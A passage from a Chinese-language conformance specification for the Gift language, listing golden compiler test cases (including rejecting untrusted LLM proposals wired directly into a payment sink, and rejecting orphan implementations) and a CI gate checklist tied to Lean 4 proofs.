type Invoice = { id: u64, total: Decimal<2> }
spec Invoice_is_codec: wire.Codec<Invoice>
```
- **Expected Outcome**: `PASS` — `Invoice` 为当前包本地类型，满足 `ordered_covered_type_coherence` 与全局实现唯一性。

### `GCT-35` [REJECT] 将 LLM 输出 `Untrusted<AgentProposal>` 直接接入 `Pay` 资金汇点
- **Lean 4 Gate Module**: `Gift21_AiAgentUntrustedPolicyGate.lean` (`ai_zero_bypass_policy`, `ai_zero_bypass_under_prompt_injection`)
- **中文说明**：禁止将未经 Zone A 策略闸门验证的 AI 提案直接传入高危副作用汇点（如 `Pay.disburse`），必须在类型与策略层彻底阻断。
```gift
module bad.ai_sink
use std.ai
fn reckless_agent(prop: Untrusted<AgentProposal>) with Pay {
    Pay.disburse(prop)
}
```
- **Expected Outcome**: `REJECT` — `E-AI-UNTRUSTED-SINK`（拒绝 `Untrusted<AgentProposal>` 绕过 `ai.policy_gate` 直连 `Pay` 汇点）。

### `GCT-36` [REJECT] 为外部类型实现外部协议（孤儿实现违例）
- **Lean 4 Gate Module**: `Gift11_CoherenceOrphanRuleAndWire.lean` (`orphan_rule_global_coherence`, `global_impl_uniqueness`)
- **中文说明**：当协议与目标类型均来自外部依赖包时，在当前模块定义实现会导致多包合并冲突（破坏 `global_impl_uniqueness`），必须编译期拒绝。
```gift
module bad.orphan
use ext_a.Show
use ext_b.ForeignMoney
spec illegal_orphan: Show<ForeignMoney>
```
- **Expected Outcome**: `REJECT` — `E-COH-ORPHAN-IMPL`（一致性检查器拒绝外部协议与外部类型的孤儿实现，维护全局唯一派发）。

---

## 10. 机械化 CI 一致性门禁清单（Conformance Gate Checklist）

1. **全量通过率要求**：36/36（18 `PASS` + 18 `REJECT`），允许偏差为 0；任何 `REJECT` 用例若返回其他错误码或静默通过，均视为门禁失败。
2. **形式化同步约束**：凡修改上述任一用例的语义或错误码，必须同步更新对应 `lean4_core_gate/Gift*.lean` 定理并通过 `lake build`（0 `sorry`、0 自定义公理）。
3. **跨后端一致要求**：同一组 36 个黄金用例在 `gift-vm`、Rust AOT 与 Wasm 后端上必须产生位级一致的裁决结果（`Gift15_FourTracksUnifiedPillar.lean`：`ddc_no_silent_miscompilation`）。
